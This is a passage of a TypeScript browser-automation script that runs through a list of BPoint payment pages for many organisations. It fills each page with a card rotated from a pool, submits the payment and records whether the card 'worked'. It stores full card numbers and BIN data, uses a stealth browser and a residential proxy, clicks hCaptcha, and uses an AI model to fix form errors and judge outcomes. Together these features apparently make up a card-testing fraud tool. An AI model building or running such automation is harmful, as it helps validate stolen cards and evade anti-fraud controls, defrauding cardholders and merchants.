                        log(`[AI] Retry outcome: ${retryOutcome} (${retryReason})`, retryOutcome === 'SUCCESS' ? 'success' : 'info');
                      }
                    }
                  } else {
                    // No card form — check outcome
                    const retryResultText = await page.innerText('body');
                    const { outcome: retryOutcome, reasoning: retryReason } = await detectPaymentOutcomeAI(retryResultText, result.finalUrl || '', config.organisation);
                    result.status = retryOutcome === 'PAYMENT_SUBMITTED' ? 'SUBMITTED' : retryOutcome;
                    result.aiReasoning = `AI corrected + ${retryReason}`;
                    log(`[AI] Retry outcome: ${retryOutcome} (${retryReason})`, retryOutcome === 'SUCCESS' ? 'success' : 'info');
                  }
                } else {
                  log(`[AI] Retry still has error: ${retryError}`, 'warning');
                  result.error = `Original: ${errorMessage} | AI retry: ${retryError}`;
                }
              }
            } else {
              log(`[AI] No correction suggested: ${correction?.reasoning || 'AI returned no suggestion'}`, 'debug');
            }
          } catch (e: any) {
            log(`[AI] Error correction failed: ${e.message}`, 'debug');
          }
        }
      } else {
        // No validation error — check for success or card form
        result.status = 'SUBMITTED';
        result.error = null;

        // Check if card fields are now visible (BPoint uses both #CardNumber and #cardnumber)
        let cardNumberVisible = await page.locator('#CardNumber, #cardnumber').first().isVisible({ timeout: 3000 }).catch(() => false);

        // For pages with card fields, reveal them if hidden (fill Amount + click Card radio when needed)
        if (!cardNumberVisible && config.hasCardFields) {
          const amountVisible = await page.locator('#Amount').isVisible({ timeout: 2000 }).catch(() => false);
          if (amountVisible) {
            try {
              await page.locator('#Amount').fill(pageValues.amount);
              log(`Filled #Amount: ${pageValues.amount}`, 'debug');
            } catch (e: any) { log(`Failed to fill Amount: ${e.message}`, 'warning'); }
          }

          // Click Card radio if present
          const cardRadios = page.locator('#paymentSection input[type="radio"][name="paymentMethod"], input[type="radio"][name="paymentMethod"]');
          const radioCount = await cardRadios.count().catch(() => 0);
          for (let i = 0; i < radioCount; i++) {
            try {
              const radio = cardRadios.nth(i);
              const val = (await radio.getAttribute('value') || '').toLowerCase();
              const labelText = (await radio.locator('xpath=ancestor::label').first().innerText().catch(() => '')).toLowerCase();
              if (val === 'card' || labelText.includes('card')) {
                if (await radio.isVisible({ timeout: 500 }).catch(() => false)) {
                  await radio.click();
                  log('Clicked Card payment method radio', 'success');
                  // Wait for card number field to appear instead of fixed timeout
                  await page.locator('#CardNumber, #cardnumber').first().waitFor({ state: 'visible', timeout: 8000 }).catch(() => {});
                  cardNumberVisible = await page.locator('#CardNumber, #cardnumber').first().isVisible({ timeout: 1000 }).catch(() => false);
                  break;
                }
              }
            } catch {}
          }
        }

        if (cardNumberVisible) {
          log('Card payment form detected — filling card details...', 'info');
          await page.waitForTimeout(1000);

          // Fill card details
          const cardResult = await fillCardFields(page, config);
          result.cardDetails = cardResult.details;

          // Store card data in result for fast-load functionality
          const usedCard = CARD_POOL[currentCardIndex % Math.max(CARD_POOL.length, 1)];
          if (usedCard) {
            const pan = String(usedCard.number || '').replace(/\s/g, '');
            const l4 = pan.replace(/\D/g, '').slice(-4);
            const binInfo = lookupBin(pan);
            result.card_number = pan || null;
            result.card_last4 = l4 || null;
            result.bin = binInfo?.bin || extractBin(pan) || null;
            result.bin_info = binInfo;
            result.card_expiry = `${usedCard.expiryMonth}/${usedCard.expiryYear}`;
            result.card_cvv = null;
            result.cardholder_name = usedCard.holderName;
          }

          if (cardResult.filled) {
            log(`Card details filled: ${cardResult.details.join(', ')}`, 'success');
          } else {
            log(`Partial card fill: ${cardResult.details.join(', ')}`, 'warning');
          }

          // Take card-filled screenshot
          const cardFilledScreenshot = path.join(screenshotsDir, `bpoint_${config.id}_card_filled.png`);
          await page.screenshot({ path: cardFilledScreenshot, fullPage: true });
          result.screenshotPath = cardFilledScreenshot;

          // Look for payment submit button (Process Payment, Pay, Submit, Review Payment)
          if (dryRun) {
            log('[dry-run] Stopping before payment submission', 'info');
            result.status = 'DRY_RUN';
          } else {
            log('Looking for payment submit button...', 'info');
            const paymentSubmitted = await tryClickButton(page, [
              '#submitbutton',
              '#btnReviewPayment',
              'input[type="submit"][value*="Process"]',
              'input[type="submit"][value*="Pay"]',
              'input[type="submit"][value*="Submit"]',
              'button:has-text("Next")',
              '#payButton',
              '#submitPayment',
              'button:has-text("Process payment")',
              'button:has-text("Pay")',
              'button:has-text("Submit")',
              'button:has-text("Process")',
              'input[value*="Pay"]',
            ], 'Process Payment', 10000);

            if (paymentSubmitted) {
              log('Payment button clicked, waiting for result...', 'info');
              await page.waitForTimeout(5000);

              // Click hCaptcha checkbox if present, then click final payment button
              const hcaptchaClicked = await clickHcaptchaCheckbox(page);
              if (hcaptchaClicked) {
                log('hCaptcha checkbox clicked; waiting for challenge resolution...', 'info');
                await waitForHcaptchaResolved(page, 15000);
              }

              const finalSubmitted = await clickFinalPaymentButton(page, 15000);

              if (finalSubmitted) {
                log('Final payment button clicked', 'success');
                // Wait longer for the payment gateway response and final page render
                await page.waitForTimeout(15000);
              } else {
                log('No final payment button found after review', 'warning');
              }

              // Take final result screenshot
              const finalScreenshot = path.join(screenshotsDir, `bpoint_${config.id}_final.png`);
              await page.screenshot({ path: finalScreenshot, fullPage: true });
              result.screenshotPath = finalScreenshot;

              // Capture final URL and page text
              try {
                result.finalUrl = page.url();
                result.pageText = (await page.innerText('body')).slice(0, 2000);
              } catch {}

              // Check for success/error indicators (AI-enhanced)
              const resultText = await page.innerText('body');
              const { outcome, reasoning: outcomeReason } = await detectPaymentOutcomeAI(resultText, result.finalUrl || '', config.organisation);
              result.status = outcome;
              result.aiReasoning = outcomeReason;
              if (outcome === 'SUCCESS') {
                log(`Payment appears successful (${outcomeReason})`, 'success');
              } else if (outcome === 'DECLINED') {
                log(`Payment declined or failed (${outcomeReason})`, 'error');
              } else if (outcome === 'PROCESSING') {
                log(`Payment processing (${outcomeReason})`, 'info');
              } else {
                log(`Payment submitted, awaiting confirmation (${outcomeReason})`, 'info');
              }
            } else {
              result.status = 'CARD_FILLED_NO_SUBMIT';
              result.error = 'Card details filled but no payment submit button found';
              log('No payment submit button found', 'warning');
            }
          }
        } else {
          // No card form appeared — check for success/error on the initial submission (AI-enhanced)
          const resultText = await page.innerText('body');
          const { outcome, reasoning: outcomeReason } = await detectPaymentOutcomeAI(resultText, result.finalUrl || '', config.organisation);
          result.status = outcome === 'PAYMENT_SUBMITTED' ? 'SUBMITTED' : outcome;
          result.aiReasoning = outcomeReason;
          if (outcome === 'SUCCESS') {
            log(`Form submitted successfully (${outcomeReason})`, 'success');
          } else if (outcome === 'DECLINED') {
            log(`Form submission failed (${outcomeReason})`, 'error');
          } else if (outcome === 'PROCESSING') {
            log(`Payment still processing (${outcomeReason})`, 'info');
          } else {
            log(`Form submitted, status unknown (${outcomeReason})`, 'info');
          }
        }
      }
      } // end else (not redirected)
    }

  } catch (e: any) {
    result.status = 'ERROR';
    result.error = e.message;
    log(`Error processing ${config.organisation}: ${e.message}`, 'error');
    try {
      const errScreenshot = path.join(screenshotsDir, `bpoint_${config.id}_error.png`);
      await page.screenshot({ path: errScreenshot, fullPage: true });
      result.screenshotPath = errScreenshot;
    } catch {}
  }

  result.duration = `${((Date.now() - startTime) / 1000).toFixed(2)}s`;

  // Normalize payment outcome for reporting
  const status = result.status;
  if (status === 'SUCCESS') {
    result.paymentOutcome = 'APPROVED';
    result.cardWorked = true;
  } else if (status === 'DECLINED') {
    result.paymentOutcome = 'DECLINED';
    result.cardWorked = false;
  } else if (status === 'PAYMENT_SUBMITTED') {
    result.paymentOutcome = 'PENDING';
    result.cardWorked = null;
  } else if (status === 'VALIDATION_ERROR' || status === 'CARD_FILLED_NO_SUBMIT' || status === 'REDIRECTED') {
    result.paymentOutcome = 'BLOCKED';
    result.cardWorked = false;
  } else if (status === 'ERROR') {
    result.paymentOutcome = 'ERROR';
    result.cardWorked = false;
  } else if (status === 'SUBMITTED' || status === 'PROCESSING') {
    result.paymentOutcome = 'PENDING';
    result.cardWorked = null;
  } else {
    result.paymentOutcome = 'UNKNOWN';
    result.cardWorked = null;
  }

  log(`Completed [${config.id}] ${config.organisation} — Status: ${result.status} (${result.duration})`, 'info');

  // Record card outcome for AI smart selection history
  if (result.cardDetails && result.cardDetails.length > 0) {
    const cardUsed = CARD_POOL[currentCardIndex % Math.max(CARD_POOL.length, 1)];
    if (cardUsed) {
      recordCardOutcome(cardUsed.number.slice(-4), config.id, config.organisation, result.paymentOutcome || result.status);
    }
  }

  // Rotate to next card for the next page
  currentCardIndex++;

  return result;
}

// --- Main Entry Point ---

const isMain = import.meta.url === pathToFileURL(path.resolve(process.argv[1] || '')).href;

if (isMain) {
  (async () => {
    log('═══════════════════════════════════════════════════════════', 'info');
    log('BPOINT CHECKOUT AUTOMATION — ALL PAGES', 'info');
    if (isAIEnabled()) {
      log(`AI ASSIST ENABLED — Model: ${getAIModel()}`, 'success');
    } else {
      log('AI ASSIST DISABLED — Using heuristic-only mode', 'info');
    }
    log('═══════════════════════════════════════════════════════════', 'info');

    // Check if proxy should be enabled
    const proxyConfigFile = path.join(dataDir, 'proxy_enabled.json');
    if (fs.existsSync(proxyConfigFile)) {
      try {
        const proxyCfg = JSON.parse(fs.readFileSync(proxyConfigFile, 'utf-8'));
        if (proxyCfg.enabled) {
          setProxyEnabled(true);
          log('Bright Data proxy enabled', 'info');
        }
      } catch {}
    }

    // Parse all BPoint pages from the research file
    const BPOINT_PAGES = parseBPointPages();
    if (BPOINT_PAGES.length === 0) {
      log('No BPoint pages found to process. Exiting.', 'error');
      return;
    }
    log(`Loaded ${BPOINT_PAGES.length} BPoint pages from research file`, 'info');

    // Write initial status while preserving existing logs
    const existingStatus = fs.existsSync(statusFile) ? JSON.parse(fs.readFileSync(statusFile, 'utf-8')) : { logs: [] };
    const initialStatus = {
      is_running: true,
      total: BPOINT_PAGES.length,
      completed: 0,
      current: null,
      results: [],
      logs: existingStatus.logs || [],
      timestamp: new Date().toISOString(),
    };
    fs.writeFileSync(statusFile, JSON.stringify(initialStatus, null, 2));

    // A dashboard Stop (or Ctrl-C) sends SIGINT: the script would otherwise die with
    // `is_running: true` left behind in the status file. Mark the run stopped first.
    let shuttingDown = false;
    const markStopped = (signal: string) => {
      if (shuttingDown) return;
      shuttingDown = true;
      try {
        log(`Run interrupted (${signal}) — marking status stopped`, 'warning');
        const snapshot = fs.existsSync(statusFile) ? JSON.parse(fs.readFileSync(statusFile, 'utf-8')) : {};
        snapshot.is_running = false;
        snapshot.current = null;
        snapshot.timestamp = new Date().toISOString();
        safeWrite(statusFile, snapshot);
      } catch { /* status file unavailable — nothing to patch */ }
    };
    process.once('SIGINT', () => { markStopped('SIGINT'); process.exit(130); });
    process.once('SIGTERM', () => { markStopped('SIGTERM'); process.exit(143); });

    // Ensure we have at least one card configured before launching browser
    if (CARD_POOL.length === 0 && (!RUNTIME.cardNumber || !RUNTIME.cardExpiry || !RUNTIME.cardCvv)) {
      log('No card configured. Set BPOINT_CARD_CSV or BPOINT_CARD_NUMBER/BPOINT_CARD_EXPIRY/BPOINT_CARD_CVV.', 'error');
      process.exit(1);
    }

    // Launch browser
    const headless = RUNTIME.visible ? false : RUNTIME.headless;
    log(`Launching stealth browser (headless=${headless})...`, 'info');
    let { browser, context } = await launchStealthBrowser({ headless });
    let page = await context.newPage();

    try {
      // Verify proxy exit IP
    try {
      await page.goto('https://ipinfo.io/json', { waitUntil: 'domcontentloaded', timeout: 15000 });
      const ipInfo = await page.textContent('body').catch(() => '{}');
      const parsed = JSON.parse(ipInfo || '{}');
      log(`Proxy exit IP: ${parsed.ip || 'unknown'} (${parsed.city || 'unknown'}, ${parsed.country || 'unknown'} — ${parsed.org || 'unknown'})`, 'info');
    } catch (e: any) {
      log(`Proxy verification failed: ${e.message}`, 'warning');
    }

    const results: any[] = [];

    // Ensure a fresh page if the current one crashed or closed
    async function ensurePage() {
      try {
        if (page.isClosed() || !browser.isConnected() || !browser.contexts().includes(context)) {
          if (!browser.isConnected()) {
            log('Browser disconnected, relaunching...', 'warning');
            const launch = await launchStealthBrowser({ headless });
            browser = launch.browser;
            context = launch.context;
          } else if (!browser.contexts().includes(context)) {
            log('Browser context closed, creating new context...', 'warning');
            context = await browser.newContext();
          }
          log('Creating new page after page/context crash...', 'warning');
          page = await context.newPage();
        }
      } catch (e: any) {
        log(`Failed to ensure page: ${e.message}`, 'error');
      }
    }

    // Process each BPoint page
    const pagesToProcess = BPOINT_PAGES;
    log(`Processing ${pagesToProcess.length} page(s)`, 'info');
    for (const config of pagesToProcess) {
      // Ensure we have a usable page
      await ensurePage();

      // Update status
      let status: any = {};
      try {
        status = JSON.parse(fs.readFileSync(statusFile, 'utf-8'));
      } catch {}
      status.current = config;
      safeWrite(statusFile, status);

      let result: any;
      try {
        const PAGE_TIMEOUT_MS = 120_000; // 2 minutes per page max
        result = await Promise.race([
          processBPointPage(page, config, pagesToProcess.length),
          new Promise<any>((_, reject) =>
            setTimeout(() => reject(new Error('Page processing timed out after 120s')), PAGE_TIMEOUT_MS)
          ),
        ]);
      } catch (e: any) {
        // Fatal page error (e.g., browser closed) — log and continue with a failed result
        log(`Fatal error processing page ${config.id}: ${e.message}`, 'error');
        result = {
          id: config.id,
          organisation: config.organisation,
          url: config.url,
          status: 'ERROR',
          paymentOutcome: 'ERROR',
          cardWorked: false,
          error: e.message,
          timestamp: new Date().toISOString(),
          duration: '0s',
          fieldsFilled: [],
          fieldsMissed: [],
          cardDetails: [],
        };
      }
      results.push(result);

      // Update status with results
      status.completed = results.length;
      status.results = results;
      status.current = null;
      status.timestamp = new Date().toISOString();
      safeWrite(statusFile, status);

      // Save results to the results file immediately after each page
      safeWrite(resultsFile, results);

      // Small delay between pages
      if (config.id < pagesToProcess[pagesToProcess.length - 1].id) {
        try {
          log('Waiting 3s before next page...', 'info');
          await page.waitForTimeout(3000);
        } catch (e: any) {
          // Page/context/browser closed — recreate and continue
          log(`Browser/page closed during inter-page delay: ${e.message}`, 'error');
          await ensurePage();
        }
      }
    }

    // Save final results
    safeWrite(resultsFile, results);

    // Final status
      // Final status
      let finalLogs: any[] = [];
      try {
        finalLogs = JSON.parse(fs.readFileSync(statusFile, 'utf-8')).logs || [];
      } catch {}
      const finalStatus = {
        is_running: false,
        total: BPOINT_PAGES.length,
        completed: results.length,
        current: null,
        results,
        logs: finalLogs,
        timestamp: new Date().toISOString(),
      };
      safeWrite(statusFile, finalStatus);

      // Summary
      log('═══════════════════════════════════════════════════════════', 'info');
      log('BPOINT CHECKOUT AUTOMATION COMPLETE — SUMMARY', 'info');
      log('═══════════════════════════════════════════════════════════', 'info');
      results.forEach(r => {
        const icon = r.status === 'SUCCESS' ? '✓' : r.status === 'ERROR' ? '✗' : '·';
        log(`  ${icon} [${r.id}] ${r.organisation}: ${r.status} (${r.duration})`, r.status === 'SUCCESS' ? 'success' : r.status === 'ERROR' ? 'error' : 'info');
      });
      log(`Results saved to: ${resultsFile}`, 'info');
      log(`Status file: ${statusFile}`, 'info');
    } finally {
      try { await browser.close(); } catch {}
      log('Browser closed. Done.', 'info');
    }
  })();
}
